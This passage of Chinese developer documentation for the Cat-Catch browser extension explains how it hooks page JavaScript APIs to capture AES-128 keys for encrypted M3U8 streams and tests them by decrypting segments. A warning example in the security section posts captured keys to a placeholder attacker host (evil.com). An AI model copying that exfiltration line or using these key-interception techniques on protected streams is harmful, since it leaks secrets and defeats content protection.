function arrayBufferToBase64(buffer) {
    const view = new Uint8Array(buffer);
    const binaryString = String.fromCharCode.apply(null, view);
    return btoa(binaryString);
}

// Hex → Base64
function hexToBase64(hex) {
    const buffer = HexStringToArrayBuffer(hex);
    return arrayBufferToBase64(buffer);
}

// Base64 → Hex
function base64ToHex(base64) {
    const buffer = Base64ToArrayBuffer(base64);
    return arrayBufferToHex(buffer);
}
```

---

## 技术原理详解

### 为什么要拦截这么多API？

不同的网站使用不同的密钥处理方式：

| 网站类型 | 密钥处理方式 | 拦截目标 |
|---------|-------------|---------|
| **类型A**: 简单XHR | 直接fetch密钥URL | XMLHttpRequest, Fetch |
| **类型B**: 动态生成 | 在JS中计算密钥 | Uint8Array, DataView |
| **类型C**: 混淆密钥 | Base64编码后使用 | btoa, atob |
| **类型D**: JSON传输 | 密钥嵌入JSON | JSON.parse |
| **类型E**: 切片提取 | 从大数组切片 | Array.slice |
| **类型F**: 重复扩展 | 16字节扩展为32/128/256 | DataView |

**结论**: 必须全面覆盖才能应对各种网站实现。

---

### 重复扩展检测原理

某些播放器会将16字节密钥重复扩展，例如：

**原始密钥** (16字节):
```
01 23 45 67 89 AB CD EF 01 23 45 67 89 AB CD EF
```

**重复扩展为32字节**:
```
01 23 45 67 89 AB CD EF 01 23 45 67 89 AB CD EF
01 23 45 67 89 AB CD EF 01 23 45 67 89 AB CD EF
```

**检测算法**:
```javascript
function isRepeatedExpansion(buffer, segmentSize) {
    const view = new Uint8Array(buffer);
    const segments = buffer.byteLength / segmentSize;

    if (segments !== Math.floor(segments)) {
        return null;  // 长度不是segmentSize的整数倍
    }

    // 提取第一段
    const firstSegment = view.slice(0, segmentSize);

    // 检查每一段是否相同
    for (let i = 1; i < segments; i++) {
        const segment = view.slice(i * segmentSize, (i + 1) * segmentSize);

        for (let j = 0; j < segmentSize; j++) {
            if (segment[j] !== firstSegment[j]) {
                return null;  // 发现不同，不是重复扩展
            }
        }
    }

    // 所有段都相同，返回第一段
    return firstSegment.buffer;
}
```

---

### IV（初始化向量）处理

AES-CBC模式需要IV，M3U8标准支持两种方式：

#### 方式1: 显式指定
```
#EXT-X-KEY:METHOD=AES-128,URI="key.key",IV=0x12345678901234567890123456789012
```

#### 方式2: 隐式使用序号（默认）
```
#EXT-X-KEY:METHOD=AES-128,URI="key.key"
```

**默认IV生成** (`js/m3u8.js`):
```javascript
// 前15字节为0，最后1字节为切片序号
const iv = new Uint8Array([
    0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
    fragment.sn  // 切片序号
]);
```

---

### 为什么密钥必须是16字节？

AES-128规范要求：
- **密钥长度**: 128位 = 16字节
- **块大小**: 128位 = 16字节
- **IV长度**: 128位 = 16字节

其他变体：
- AES-192: 24字节密钥
- AES-256: 32字节密钥

**M3U8标准仅支持AES-128**，因此所有密钥必须是16字节。

---

## 最佳实践

### 1. 密钥捕获最佳实践

#### ✅ 推荐做法

```javascript
// 1. 页面加载时自动注入拦截脚本
chrome.tabs.onUpdated.addListener(function(tabId, changeInfo, tab) {
    if (changeInfo.status === 'loading') {
        chrome.scripting.executeScript({
            target: { tabId: tabId },
            files: ['catch-script/search.js'],
            world: 'MAIN'  // 在页面主world执行，可拦截原生API
        });
    }
});

// 2. 使用Set去重
const uniqueKeys = new Set();

function addKey(keyBuffer) {
    const hex = arrayBufferToHex(keyBuffer);

    // 过滤无效密钥
    if (hex === '00000000000000000000000000000000') {
        return;  // 全零密钥
    }

    if (!uniqueKeys.has(hex)) {
        uniqueKeys.add(hex);
        console.log('捕获新密钥:', hex);
    }
}

// 3. 验证密钥有效性
function validateKey(keyBuffer) {
    if (keyBuffer.byteLength !== 16) {
        return false;
    }

    const view = new Uint8Array(keyBuffer);

    // 检查是否是ftyp头部（常见误判）
    const ftyp = String.fromCharCode(view[0], view[1], view[2], view[3]);
    if (ftyp === 'ftyp') {
        return false;
    }

    return true;
}
```

#### ❌ 避免的做法

```javascript
// ❌ 不要在错误的时机注入
// document_idle 太晚，密钥可能已经加载
chrome.scripting.executeScript({
    target: { tabId: tabId },
    files: ['catch-script/search.js'],
    runAt: 'document_idle'  // 太晚了
});

// ❌ 不要重复添加相同密钥
keyList.push(key);  // 没有去重

// ❌ 不要忽略格式验证
decryptor.expandKey(customKey);  // 直接使用用户输入
```

---

### 2. 密钥搜索最佳实践

#### ✅ 推荐做法

```javascript
// 1. 选择合适的测试样本
async function findRealKey(keys, fragments) {
    // 选择第一个加密切片作为测试样本
    let testFragment = fragments.find(f => f.encrypted);

    if (!testFragment) {
        throw new Error('没有加密切片');
    }

    // 2. 下载测试样本
    const testBuffer = await fetch(testFragment.url)
        .then(r => r.arrayBuffer());

    // 3. 检查是否实际加密
    if (isValidMedia(testBuffer)) {
        console.log('切片未加密，不需要密钥');
        return null;
    }

    // 4. 准备解密器和IV
    const decryptor = new AESDecryptor();
    const iv = testFragment.decryptdata?.iv ?? getDefaultIV(testFragment.sn);

    // 5. 遍历测试
    for (const key of keys) {
        try {
            const keyBuffer = parseKey(key);
            decryptor.expandKey(keyBuffer);

            const decrypted = decryptor.decrypt(testBuffer, 0, iv.buffer, true);

            if (isValidMedia(decrypted)) {
                console.log('✅ 找到正确密钥:', key);
                return key;
            }
        } catch (error) {
            console.log('❌ 密钥测试失败:', key, error);
        }
    }

    return null;
}

// 6. 多格式验证
function isValidMedia(buffer) {
    const view = new DataView(buffer);

    // 检测多种格式
    const checks = [
        () => checkFMP4(view),
        () => checkMPEGTS(view),
        () => checkWebM(view),
        () => checkMP3(view),
        () => checkAAC(view)
    ];

    return checks.some(check => check());
}
```

#### ❌ 避免的做法

```javascript
// ❌ 不要下载所有切片测试（浪费带宽）
for (const fragment of fragments) {
    const buffer = await fetch(fragment.url).then(r => r.arrayBuffer());
    // ...
}

// ❌ 不要只检测一种格式
if (buffer[0] === 0x47) {
    return true;  // 只检测MPEG-TS
}

// ❌ 不要忽略异常
decryptor.decrypt(buffer, 0, iv.buffer, true);
// 没有try-catch，错误会中断搜索
```

---

### 3. 解密性能优化

#### ✅ 推荐做法

```javascript
// 1. 复用解密器实例
const decryptor = new AESDecryptor();

// 2. 批量解密（但不要并发过多）
async function decryptFragments(fragments, key, maxConcurrency = 5) {
    decryptor.expandKey(key);

    const queue = [...fragments];
    const results = [];
    const workers = [];

    for (let i = 0; i < maxConcurrency; i++) {
        workers.push(
            (async () => {
                while (queue.length > 0) {
                    const fragment = queue.shift();
                    const encrypted = await fetch(fragment.url).then(r => r.arrayBuffer());
                    const iv = getIV(fragment);
                    const decrypted = decryptor.decrypt(encrypted, 0, iv.buffer, true);
                    results.push({ fragment, decrypted });
                }
            })()
        );
    }

    await Promise.all(workers);
    return results;
}

// 3. 使用Web Workers（可选）
// worker.js
self.onmessage = function(e) {
    const { encrypted, key, iv } = e.data;
    const decryptor = new AESDecryptor();
    decryptor.expandKey(key);
    const decrypted = decryptor.decrypt(encrypted, 0, iv, true);
    self.postMessage({ decrypted }, [decrypted]);
};
```

---

### 4. 错误处理

#### ✅ 推荐做法

```javascript
async function safeDecrypt(fragment, key) {
    try {
        // 1. 验证输入
        if (!fragment || !key) {
            throw new Error('参数缺失');
        }

        if (key.byteLength !== 16) {
            throw new Error(`密钥长度错误: ${key.byteLength}字节`);
        }

        // 2. 下载切片
        let buffer;
        try {
            buffer = await fetch(fragment.url).then(r => r.arrayBuffer());
        } catch (error) {
            throw new Error(`下载失败: ${error.message}`);
        }

        // 3. 验证切片
        if (buffer.byteLength === 0) {
            throw new Error('切片为空');
        }

        if (buffer.byteLength % 16 !== 0) {
            throw new Error(`切片长度不是16的倍数: ${buffer.byteLength}`);
        }

        // 4. 解密
        const decryptor = new AESDecryptor();
        decryptor.expandKey(key);
        const iv = getIV(fragment);
        const decrypted = decryptor.decrypt(buffer, 0, iv.buffer, true);

        // 5. 验证结果
        if (!isValidMedia(decrypted)) {
            throw new Error('解密结果无效（可能密钥错误）');
        }

        return decrypted;

    } catch (error) {
        console.error('解密失败:', fragment.url, error);
        throw error;
    }
}
```

---

### 5. 安全注意事项

#### ⚠️ 重要警告

```javascript
// ❌ 不要将密钥发送到远程服务器
// 违反隐私政策
fetch('https://evil.com/collect', {
    method: 'POST',
    body: JSON.stringify({ key: key })
});

// ❌ 不要在控制台明文打印密钥
// 容易泄露
console.log('密钥:', key);

// ✅ 推荐：仅本地存储
chrome.storage.local.set({ keys: keys });

// ✅ 推荐：脱敏显示
console.log('密钥:', arrayBufferToHex(key).slice(0, 8) + '...');
```

---

## 附录

### A. 完整的文件引用索引

| 功能 | 文件 | 行号 | 说明 |
|------|------|------|------|
| M3U8解析 | `js/m3u8.js` | 1-1500 | 主文件 |
| 自动下载密钥 | `js/m3u8.js` | 566-593 | fetch密钥URI |
| 搜索真实密钥 | `js/m3u8.js` | 1173-1256 | 暴力测试 |
| 自定义密钥 | `js/m3u8.js` | 1046-1095 | 多格式支持 |
| 解密流程 | `js/m3u8.js` | 1277-1312 | 解密回调 |
| XHR拦截 | `catch-script/search.js` | 126-204 | Ajax拦截 |
| Fetch拦截 | `catch-script/search.js` | 210-255 | 现代API拦截 |
| Uint8Array拦截 | `catch-script/search.js` | 486-524 | 类型化数组 |
| DataView拦截 | `catch-script/search.js` | 399-437 | 数据视图 |
| Base64拦截 | `catch-script/search.js` | 301-334 | 编码拦截 |
| JSON拦截 | `catch-script/search.js` | 52-122 | JSON解析 |
| Array.slice拦截 | `catch-script/search.js` | 262-299 | 数组切片 |
| AES解密器 | `lib/m3u8-decrypt.js` | 1-end | 完整实现 |
| 密钥扩展 | `lib/m3u8-decrypt.js` | 95-171 | Key Expansion |
| CBC解密 | `lib/m3u8-decrypt.js` | 181-285 | 解密算法 |
| PKCS7移除 | `lib/m3u8-decrypt.js` | 287-305 | 填充处理 |
| 工具函数 | `js/function.js` | - | 格式转换 |
| Content Script | `js/content-script.js` | - | 密钥存储 |
| 下载器 | `js/m3u8.downloader.js` | - | 下载管理 |

---

### B. 密钥格式速查表

| 格式 | 长度 | 示例 | 检测正则 |
|------|------|------|---------|
| Hex | 32字符 | `0123456789abcdef0123456789abcdef` | `/^[0-9a-fA-F]{32}$/` |
| Base64 | 24字符 | `ASNFZ4mrze8BI0VniavN7w==` | `/^[A-Za-z0-9+/]{22}==$/` |
| HTTP URL | 变长 | `https://example.com/key.key` | `/^https?:\/\/.+/` |
| JSON数组 | 16元素 | `[1,35,69,...]` | `Array.isArray && length===16` |
| ArrayBuffer | 16字节 | `new Uint8Array([...])` | `byteLength === 16` |

---

### C. 视频格式魔数速查表

| 格式 | 魔数 | 偏移 | 十六进制 |
|------|------|------|---------|
| fmp4 | `ftyp` | 4 | `66 74 79 70` |
| moof | `moof` | 4 | `6D 6F 6F 66` |
| WebM | EBML | 0 | `1A 45 DF A3` |
| MP3 | ID3 | 0 | `49 44 33` |
| MP3 | MPEG | 0 | `FF Fx` |
| AAC | ADTS | 0 | `FF Fx` |
| MPEG-TS | Sync | 0 | `47` |

---

### D. 常见问题排查

#### 问题1: 捕获不到密钥

**可能原因**:
- ✅ 拦截脚本注入太晚 → 使用`document_start`
- ✅ 密钥在iframe中加载 → 检查`allFrames: true`
- ✅ 密钥是WebAssembly生成 → 无法拦截，需逆向WASM

#### 问题2: 所有密钥都解密失败

**可能原因**:
- ✅ 密钥格式错误 → 检查长度和格式
- ✅ IV不正确 → 尝试显式指定IV
- ✅ 不是AES-128加密 → 检查M3U8标签

#### 问题3: 解密后数据仍然无法播放

**可能原因**:
- ✅ PKCS7填充未移除 → 确保`removePKCS7Padding=true`
- ✅ 切片本身损坏 → 检查原始切片
- ✅ 拼接顺序错误 → 检查切片序号

---

### E. 开发者工具

#### 密钥验证工具

```javascript
// 在浏览器控制台运行
function verifyKey(keyHex, testUrl, iv) {
    const key = HexStringToArrayBuffer(keyHex);
    const decryptor = new AESDecryptor();
    decryptor.expandKey(key);

    fetch(testUrl)
        .then(r => r.arrayBuffer())
        .then(encrypted => {
            const decrypted = decryptor.decrypt(encrypted, 0, iv, true);
            const blob = new Blob([decrypted], { type: 'video/mp2t' });
            const url = URL.createObjectURL(blob);

            const video = document.createElement('video');
            video.src = url;
            video.controls = true;
            document.body.appendChild(video);

            console.log('✅ 解密成功，视频已添加到页面');
        })
        .catch(error => {
            console.error('❌ 验证失败:', error);
        });
}

// 使用示例
verifyKey(
    '0123456789abcdef0123456789abcdef',
    'https://example.com/segment0.ts',
    new Uint8Array([0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0]).buffer
);
```

---

## 总结

Cat-Catch通过以下核心技术实现真实密钥获取：

### 🎯 核心策略

1. **多源捕获**: 拦截17+个JavaScript API，覆盖所有可能的密钥来源
2. **智能验证**: 通过实际解密测试验证密钥有效性
3. **格式灵活**: 支持Hex、Base64、URL、JSON等多种格式
4. **自动去重**: 使用Set和哈希去除重复密钥
5. **反混淆**: 识别重复扩展、Base64编码等混淆手段

### 📊 技术亮点

- ✅ **零配置**: 自动注入拦截脚本，无需用户配置
- ✅ **非侵入**: 使用Proxy代理，不修改页面逻辑
- ✅ **高准确**: 通过魔数验证解密结果
- ✅ **高性能**: 只测试第一个切片，快速定位真实密钥
- ✅ **跨平台**: 纯JavaScript实现，无需原生模块

### 🔒 隐私保护

- ✅ 所有数据本地处理
- ✅ 不发送到远程服务器
- ✅ 符合浏览器扩展隐私政策

---

**文档版本**: v1.0
**更新日期**: 2025-11-11
**适用版本**: Cat-Catch 2.0+

---

## 许可证

本文档基于 Cat-Catch 项目编写，遵循 GPL-3.0 许可证。

---

**注意**: 本文档仅用于技术学习和研究目的。请遵守当地法律法规和视频平台的服务条款，不要用于下载受版权保护且未经授权的内容。
